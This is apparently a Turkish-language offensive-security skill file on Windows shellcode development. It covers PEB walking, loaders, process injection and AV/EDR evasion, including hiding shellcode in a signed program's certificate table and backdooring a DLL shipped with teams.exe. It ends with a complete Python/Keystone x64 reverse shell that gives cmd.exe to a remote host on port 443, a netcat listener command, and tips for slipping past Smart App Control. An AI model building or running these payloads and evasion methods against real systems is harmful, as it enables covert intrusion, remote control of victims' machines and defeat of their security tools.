---
name: offensive-shellcode
description: "Saldırgan güvenlik (offensive security) angajmanları için shellcode geliştirme referansı. Özel x86/x64 shellcode yazarken, position-independent code (PIC) uygularken, shellcode loader oluştururken, AV/EDR tespitinden kaçarken veya PE dosyalarını shellcode'a çevirirken kullanın. Null byte kaçınma, API hashing, encoder/decoder desenleri, staged vs stageless payload'lar, Windows PEB dolaşımı ve platformlar-arası shellcode tekniklerini kapsar."
---

## Shellcode Geliştirme Akışı

1. Konsepti ve hedef platformu tanımlayın (x86/x64, Windows/Linux/macOS)
2. Position-independent tekniklerle assembly yazın
3. Binary'yi çıkarıp kontrollü ortamda test edin
4. Null byte kaçınma ve optimizasyonları uygulayın
5. Statik tespit atlatmak için encode/encrypt edin
6. Loader ile paketleyin ve dağıtım yöntemini seçin

---

## Temel Kavramlar

### Yürütme Deseni (Allocate-Write-Execute)

Doğrudan `PAGE_EXECUTE_READWRITE` kullanmayın — şu tercih edilir:
1. `PAGE_READWRITE` ile ayırın (allocate)
2. Shellcode'u ayrılan bölgeye yazın
3. `VirtualProtect` çağırarak `PAGE_EXECUTE_READ`'a geçin

```c
char *dest = VirtualAlloc(NULL, 0x1234, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
memcpy(dest, shellcode, 0x1234);
VirtualProtect(dest, 0x1234, PAGE_EXECUTE_READ, &old);
((void(*)())dest)();
```

### Position-Independent Code (PIC) Teknikleri

| Yöntem | Platform | Notlar |
|--------|----------|-------|
| Call/Pop | Windows | Sonraki adresi push et, register'a pop et |
| FPU durumu | Windows | `fstenv` instruction pointer'i kaydeder |
| SEH | Windows | Exception handler EIP'yi saklar |
| GOT | Linux | Global Offset Table |
| VDSO | Linux | Çekirdek tarafından sağlanan shared object |

---

## Windows API Çözümleme (PEB Walk)

İmportsız `kernel32.dll` bulma:

1. `gs:[0x60]` (x64) veya `fs:[0x30]` (x86) üzerinden `PEB` al
2. `PEB->Ldr.InMemoryOrderModuleList` dolaş — sıra: exe → ntdll → kernel32
3. Modül adlarını hash-karşılaştırarak `kernel32`'yi konumlandır
4. Export Address Table'ı (EAT) ayrıştır
5. Ad hash'iyle `GetProcAddress` bulun, sonra `LoadLibraryA` çözümlensin
6. `LoadLibraryA` ile `WS2_32.dll` yüklensin, Winsock fonksiyonları çözümlensin

**PEB walk hata ayıklamak için WinDbg yardımcıları:**
```bash
dt nt!_TEB -y ProcessEnvironmentBlock @$teb
dt nt!_PEB -y Ldr <peb_addr>
dt -r _PEB_LDR_DATA <ldr_addr>
dt _LDR_DATA_TABLE_ENTRY (<init_flink_addr> - 0x10)
lm m kernel32   # verify base address
r @r8           # check register
```

---

## Shellcode Loader'lar

### Loader Sorumlulukları

- Ortam doğrulama / key'leme (sandbox tespiti)
- Shellcode decryption
- Güvenli bellek tahsisi ve injection
- Inject ettikten sonra işi bitirir

**Önerilen diller:** Zig (küçük, runtime yok), Rust (güvenli), Nim, Go (runtime imzalarına dikkat)

### Allocation Fazı

`RWX` tahsislerinden kaçının — iki adımlı yol kullanın:
- `VirtualAllocEx` / `NtAllocateVirtualMemory` — `RW` tahsis edin
- `ZwCreateSection` + `NtMapViewOfSection` — alternatif yaklaşım
- Yazdıktan sonra: `VirtualProtectEx` ile `RX`'e geçin

**Diğer seçenekler:** code cave'lar, stack/heap (DEP kapalıyken)

### Write Fazı

- `WriteProcessMemory` / `NtWriteVirtualMemory`
- Mapped section'a `memcpy`

**Evasion ipuçları:**
- Shellcode'un önüne dummy opcode'lar ekleyin
- Parçalara bölün, rastgele sırayla yazın
- Yazım aralarında gecikme ekleyin

### Execute Fazı

En çok incelenen adım — EDR, thread başlangıç adresini image-backed bellek ile karşılaştırır:

| Teknik | Notlar |
|-----------|-------|
| `CreateRemoteThread` / `ZwCreateThreadEx` | Gürültülü, yoğun izlenen |
| `NtSetContextThread` | Askıya alınmış thread'i ele geçirir |
| `NtQueueApcThreadEx` | APC injection |
| API trampoline'ler | Fonksiyon prologue'unu ezer |
| ThreadlessInject | Yeni thread oluşturmaz |

**Dolaylı yürütme kaynakları:**
- [FlavorTown](https://github.com/Wra7h/FlavorTown)
- [AlternativeShellcodeExec](https://github.com/aahmad097/AlternativeShellcodeExec)
- [ThreadlessInject](https://github.com/epi052/ThreadlessInject)

---

## PE'den-Shellcode'a Dönüşüm

| Araç | Amaç |
|------|---------|
| [Donut](https://github.com/TheWover/donut) | EXE/DLL → shellcode |
| [sRDI](https://github.com/monoxgas/sRDI) | DLL → position-independent shellcode |
| [Pe2shc](https://github.com/hasherezade/pe_to_shellcode) | PE → shellcode |
| [Amber](https://github.com/EgeBalci/amber) | Reflective PE packer |

**Açık kaynak loader'lar:**
- [ScareCrow](https://github.com/optiv/ScareCrow)
- [NimPackt-v1](https://github.com/chvancooten/NimPackt-v1)
- [NullGate](https://github.com/specterops/NullGate) — indirect syscalls + junk-write dizilimi
- [DripLoader](https://github.com/xuanxuan0/DripLoader) — parçalı RW yazımı + direct syscalls + JMP trampoline
- [ProtectMyTooling](https://github.com/mgeeky/ProtectMyTooling) — birden fazla korumayı zincirler
- Direct-syscall yardımcıları: SysWhispers3, FreshyCalls (artık temel gereklilikler)

---

## Shellcode Saklama ve Gizleme

| Konum | Risk | Notlar |
|----------|------|-------|
| `.text` içinde sabitlenmiş | Orta | Yeniden derleme gerektirir; `RW/RO` olarak saklanır |
| PE Resources (`RCDATA`) | Yüksek | AV'nin en çok taradığı |
| Ekstra PE section | Orta | Sondan ikinci section'ı kullanın |
| Certificate Table | Düşük | İmzalı PE imzasını bozmadan korur |
| İnternette barındırılmış | Değişken | [SharpShooter](https://github.com/mdsecactivebreach/SharpShooter) |

**Certificate Table tekniği** (önerilen):
- Certificate Table'ı shellcode baytlarıyla doldurun; PE header'larını güncelleyin
- Yalnızca loader DLL'i backdoor'layın (örn. `teams.exe` içindeki `ffmpeg.dll`)
- Ana yürütülebilir dosyanın imzası geçerli kalır; yalnızca DLL imzası bozulur

**Koruma:** LZMA ile sıkıştırın; saklamadan önce XOR32, RC4 veya AES ile şifreleyin.

> **Windows 11 24H2 notu:** AMSI heap taraması aktiftir. `PAGE_NOACCESS` ile tahsis edin, yerinde decrypt edin, canlı-heap taramalardan kaçınmak için `PAGE_EXECUTE_READ`'a geçirin.

---

## Evasion

### Kademeli Evasion Yükseltmesi

1. Temel shellcode yürütme (baseline)
2. XOR/AES şifreleme + obfuscation ekleme
3. Userland hook'larını atlamak için direct syscalls
4. Son çare olarak uzak süreç injection

### Yerel vs Uzak Injection

Uzak injection daha kolay tespit edilir:
- `CFG` / `CIG` uygulaması
- ETW Ti beslemeleri
- EDR call-stack geri-izleme (`NtOpenProcess` çağrılma kaynağı)
- Daha sık incelenen adımlar: OpenProcess → Allocate → Write → Execute

**Defender bypass araçları** ([DefenderBypass](https://github.com/hackmosphere/DefenderBypass)):
- `myEncoder3.py` — binary shellcode'u XOR-şifreler
- `InjectBasic.cpp` — temel C++ injector
- `InjectCryptXOR.cpp` — XOR decrypt + inject
- `InjectSyscall-LocalProcess.cpp` — direct syscalls, şüpheli IAT girişleri yok
- `InjectSyscall-RemoteProcess.cpp` — direct syscalls ile uzak süreç injection

---

## Platformlar Arası Dikkat Noktaları

### ARM64 üzerinde Windows (WoA)

- Syscall'lar ARM64 tablosuyla `ntdll!KiServiceTableArm64` içinde `SVC 0` kullanır
- Pointer Authentication (PAC) LR'yi imzalar — stack pivot'larından kaçının veya `PACIASP` ile yeniden imzalayın

### Linux 6.9+ (eBPF Arena)

- `BPF_MAP_TYPE_ARENA` map'leri yürütülebilir bellek tutabilir
- Shellcode parçalarını arena map'te gizleyin, `bpf_prog_run_pin_on_cpu` ile yürütün

### macOS (Signed System Volume)

- macOS 12+ sistem bölümünü mühürler; imzasız payload'lar orada barınamaz
- Userspace: launch agent'lar, `/Library/Apple/System/Library/Dyld/` içinde dylib hijack'leri
- Kernel kalıcılığı: mühürlü snapshot oluştur, RW mount et, inject et, `kmutil` ile yeniden imzala, bless

---

## DripLoader Tekniği

[github.com/xuanxuan0/DripLoader](https://github.com/xuanxuan0/DripLoader):

1. `NO_ACCESS` ile 64KB parçalar ayırın (reserve)
2. O havuz içinde 4KB `RW` parçalar tahsis edin
3. Shellcode'u rastgele sırayla parça parça yazın
4. `RX`'e geri koruma uygulayın
5. `ntdll!RtlpWow64CtxFromAmd64` prologue'unu JMP trampoline ile ezin
6. Her çağrı direct syscalls ile: `NtAllocateVirtualMemory`, `NtWriteVirtualMemory`, `NtCreateThreadEx`

---

## Tam x64 Reverse Shell Shellcode (Windows)

PEB walk → `GetProcAddress` → `LoadLibraryA` → Winsock connect → `CreateProcessA(cmd.exe)` uygulayan eksiksiz Python/Keystone örneği:

```python
import ctypes, struct
from keystone import *

CODE = (
# Locate kernel32 Base Address
    " start:                         "
    "   add rsp, 0xfffffffffffffdf8 ;" # Avoid Null Byte and make some space
    " find_kernel32:                 "
    "   int3                        ;" # WinDbg breakpoint (disable for release)
    "   xor rcx, rcx                ;"
    "   mov rax, gs:[rcx + 0x60]    ;" # RAX = PEB
    "   mov rax, [rax + 0x18]       ;" # RAX = PEB->Ldr
    "   mov rsi, [rax + 0x20]       ;" # RSI = InMemoryOrderModuleList
    "   lodsq                       ;"
    "   xchg rax, rsi               ;"
    "   lodsq                       ;"
    "   mov rbx, [rax + 0x20]       ;" # RBX = kernel32 base
    "   mov r8, rbx                 ;"
# Parse Export Address Table
    "   mov ebx, [rbx+0x3C]         ;" # PE signature offset
    "   add rbx, r8                 ;" # RBX = PE header
    "   xor r12,r12                 ;"
    "   add r12, 0x88FFFFF          ;"
    "   shr r12, 0x14               ;"
    "   mov edx, [rbx+r12]          ;" # EAT RVA
    "   add rdx, r8                 ;" # RDX = EAT VA
    "   mov r10d, [rdx+0x14]        ;" # NumberOfFunctions
    "   xor r11, r11                ;"
    "   mov r11d, [rdx+0x20]        ;" # AddressOfNames RVA
    "   add r11, r8                 ;" # AddressOfNames VA
# Find GetProcAddress
    "   mov rcx, r10                ;"
    " k32findfunction:               "
    "   jecxz functionfound         ;"
    "   xor ebx,ebx                 ;"
    "   mov ebx, [r11+4+rcx*4]      ;" # Function name RVA
    "   add rbx, r8                 ;" # Function name VA
    "   dec rcx                     ;"
    "   mov rax, 0x41636f7250746547 ;" # 'GetProcA'
    "   cmp [rbx], rax              ;"
    "   jnz k32findfunction         ;"
# Get function address
    " functionfound:                 "
    "   xor r11, r11                ;"
    "   mov r11d, [rdx+0x24]        ;" # AddressOfNameOrdinals RVA
    "   add r11, r8                 ;"
    "   inc rcx                     ;"
    "   mov r13w, [r11+rcx*2]       ;" # Ordinal
    "   xor r11, r11                ;"
    "   mov r11d, [rdx+0x1c]        ;" # AddressOfFunctions RVA
    "   add r11, r8                 ;"
    "   mov eax, [r11+4+r13*4]      ;"
    "   add rax, r8                 ;" # GetProcAddress VA
    "   mov r14, rax                ;" # R14 = GetProcAddress
# Resolve LoadLibraryA
    "   mov rcx, 0x41797261         ;"
    "   push rcx                    ;"
    "   mov rcx, 0x7262694c64616f4c ;"
    "   push rcx                    ;" # 'LoadLibraryA'
    "   mov rdx, rsp                ;"
    "   mov rcx, r8                 ;" # kernel32 base
    "   sub rsp, 0x30               ;"
    "   call r14                    ;" # GetProcAddress(kernel32, LoadLibraryA)
    "   add rsp, 0x40               ;"
    "   mov rsi, rax                ;" # RSI = LoadLibraryA
# LoadLibrary("WS2_32.dll")
    "   xor rax, rax                ;"
    "   mov rax, 0x6C6C             ;"
    "   push rax                    ;"
    "   mov rax, 0x642E32335F325357 ;"
    "   push rax                    ;" # 'WS2_32.dll'
    "   mov rcx, rsp                ;"
    "   sub rsp, 0x30               ;"
    "   call rsi                    ;" # LoadLibraryA("WS2_32.dll")
    "   mov r15, rax                ;" # R15 = WS2_32 base
    "   add rsp, 0x40               ;"
# WSAStartup
    "   mov rax, 0x7075             ;"
    "   push rax                    ;"
    "   mov rax, 0x7472617453415357 ;"
    "   push rax                    ;" # 'WSAStartup'
    "   mov rdx, rsp                ;"
    "   mov rcx, r15                ;"
    "   sub rsp, 0x30               ;"
    "   call r14                    ;" # GetProcAddress(ws2_32, WSAStartup)
    "   add rsp, 0x40               ;"
    "   mov r12, rax                ;"
    "   xor rcx,rcx                 ;"
    "   mov cx,408                  ;"
    "   sub rsp,rcx                 ;"
    "   lea rdx,[rsp]               ;" # lpWSAData
    "   mov cx,514                  ;" # wVersionRequired = 2.2
    "   sub rsp,88                  ;"
    "   call r12                    ;" # WSAStartup
# WSASocketA — create socket
    "   mov rax, 0x4174             ;"
    "   push rax                    ;"
    "   mov rax, 0x656b636f53415357 ;"
    "   push rax                    ;" # 'WSASocketA'
    "   mov rdx, rsp                ;"
    "   mov rcx, r15                ;"
    "   sub rsp, 0x30               ;"
    "   call r14                    ;"
    "   add rsp, 0x40               ;"
    "   mov r12, rax                ;"
    "   sub rsp,0x208               ;"
    "   xor rdx, rdx                ;"
    "   sub rsp, 88                 ;"
    "   mov [rsp+32], rdx           ;"
    "   mov [rsp+40], rdx           ;"
    "   inc rdx                     ;"
    "   mov rcx, rdx                ;"
    "   inc rcx                     ;"
    "   xor r8,r8                   ;"
    "   add r8,6                    ;"
    "   xor r9,r9                   ;"
    "   mov r9w,98*4                ;"
    "   mov ebx,[r15+r9]            ;"
    "   xor r9,r9                   ;"
    "   call r12                    ;" # WSASocketA
    "   mov r13, rax                ;" # R13 = socket handle
    "   add rsp, 0x208              ;"
# WSAConnect — connect to C2
    "   mov rax, 0x7463             ;"
    "   push rax                    ;"
    "   mov rax, 0x656e6e6f43415357 ;"
    "   push rax                    ;" # 'WSAConnect'
    "   mov rdx, rsp                ;"
    "   mov rcx, r15                ;"
    "   sub rsp, 0x30               ;"
    "   call r14                    ;"
    "   add rsp, 0x40               ;"
    "   mov r12, rax                ;"
    "   mov rcx, r13                ;" # socket handle
    "   sub rsp,0x208               ;"
    "   xor rax,rax                 ;"
    "   inc rax                     ;"
    "   inc rax                     ;"
    "   mov [rsp], rax              ;" # AF_INET = 2
    "   mov rax, 0xbb01             ;" # Port 443 (big-endian)
    "   mov [rsp+2], rax            ;"
    "   mov rax, 0x31061fac         ;" # IP 172.31.6.49 — UPDATE THIS
    "   mov [rsp+4], rax            ;"
    "   lea rdx,[rsp]               ;"
    "   mov r8, 0x16                ;" # sizeof(sockaddr_in)
    "   xor r9,r9                   ;"
    "   push r9                     ;"
    "   push r9                     ;"
    "   push r9                     ;"
    "   sub rsp, 0x88               ;"
    "   call r12                    ;" # WSAConnect
# Re-locate kernel32 and resolve CreateProcessA
    "   xor rcx, rcx                ;"
    "   mov rax, gs:[rcx + 0x60]    ;"
    "   mov rax, [rax + 0x18]       ;"
    "   mov rsi, [rax + 0x20]       ;"
    "   lodsq                       ;"
    "   xchg rax, rsi               ;"
    "   lodsq                       ;"
    "   mov rbx, [rax + 0x20]       ;"
    "   mov r8, rbx                 ;"
    "   mov rax, 0x41737365636f     ;"
    "   push rax                    ;"
    "   mov rax, 0x7250657461657243 ;"
    "   push rax                    ;" # 'CreateProcessA'
    "   mov rdx, rsp                ;"
    "   mov rcx, r8                 ;"
    "   sub rsp, 0x30               ;"
    "   call r14                    ;"
    "   add rsp, 0x40               ;"
    "   mov r12, rax                ;" # R12 = CreateProcessA
# Push cmd.exe + build STARTUPINFOA
    "   mov rax, 0x6578652e646d63   ;"
    "   push rax                    ;" # 'cmd.exe'
    "   mov rcx, rsp                ;" # lpApplicationName
    "   push r13                    ;" # hStdError = socket
    "   push r13                    ;" # hStdOutput = socket
    "   push r13                    ;" # hStdInput = socket
    "   xor rax,rax                 ;"
    "   push ax                     ;"
    "   push rax                    ;"
    "   push rax                    ;"
    "   mov rax, 0x100              ;" # STARTF_USESTDHANDLES
    "   push ax                     ;"
    "   xor rax,rax                 ;"
    "   push ax                     ;"
    "   push ax                     ;"
    "   push rax                    ;"
    "   push rax                    ;"
    "   push rax                    ;"
    "   push rax                    ;"
    "   push rax                    ;"
    "   push rax                    ;"
    "   mov rax, 0x68               ;"
    "   push rax                    ;" # cb = 0x68
    "   mov rdi,rsp                 ;" # RDI = &STARTUPINFOA
# Call CreateProcessA
    "   mov rax, rsp                ;"
    "   sub rax, 0x500              ;"
    "   push rax                    ;" # lpProcessInformation
    "   push rdi                    ;" # lpStartupInfo
    "   xor rax, rax                ;"
    "   push rax                    ;" # lpCurrentDirectory = NULL
    "   push rax                    ;" # lpEnvironment = NULL
    "   push rax                    ;"
    "   inc rax                     ;"
    "   push rax                    ;" # bInheritHandles = TRUE
    "   xor rax, rax                ;"
    "   push rax                    ;"
    "   push rax                    ;"
    "   push rax                    ;"
    "   push rax                    ;" # dwCreationFlags = 0
    "   mov r8, rax                 ;" # lpThreadAttributes = NULL
    "   mov r9, rax                 ;" # lpProcessAttributes = NULL
    "   mov rdx, rcx                ;" # lpCommandLine = 'cmd.exe'
    "   mov rcx, rax                ;" # lpApplicationName = NULL
    "   call r12                    ;" # CreateProcessA
)

ks = Ks(KS_ARCH_X86, KS_MODE_64)
encoding, count = ks.asm(CODE)
print("Encoded %d instructions..." % count)

sh = b""
for e in encoding:
    sh += struct.pack("B", e)
shellcode = bytearray(sh)

ctypes.windll.kernel32.VirtualAlloc.restype = ctypes.c_void_p
ctypes.windll.kernel32.RtlCopyMemory.argtypes = (ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t)
ctypes.windll.kernel32.CreateThread.argtypes = (
    ctypes.c_int, ctypes.c_int, ctypes.c_void_p,
    ctypes.c_int, ctypes.c_int, ctypes.POINTER(ctypes.c_int),
)

ptr = ctypes.windll.kernel32.VirtualAlloc(
    ctypes.c_int(0), ctypes.c_int(len(shellcode)),
    ctypes.c_int(0x3000), ctypes.c_int(0x40)
)
buf = (ctypes.c_char * len(shellcode)).from_buffer_copy(shellcode)
ctypes.windll.kernel32.RtlMoveMemory(ctypes.c_void_p(ptr), buf, ctypes.c_int(len(shellcode)))

print("Shellcode at %s" % hex(ptr))
input("Press ENTER to execute...")

ht = ctypes.windll.kernel32.CreateThread(
    ctypes.c_int(0), ctypes.c_int(0), ctypes.c_void_p(ptr),
    ctypes.c_int(0), ctypes.c_int(0), ctypes.pointer(ctypes.c_int(0)),
)
ctypes.windll.kernel32.WaitForSingleObject(ht, -1)
```

> **Not:** Kullanmadan önce IP'yi (`0x31061fac`) ve portu (`0xbb01`) güncelleyin. Listener: `nc -nvlp 443`
>
> **Windows 11 23H2:** Smart App Control, yerel alt ağlara giden TCP 443/4444 bağlantılarını engelleyebilir. Standart dışı bir port veya named-pipe payload kullanın.
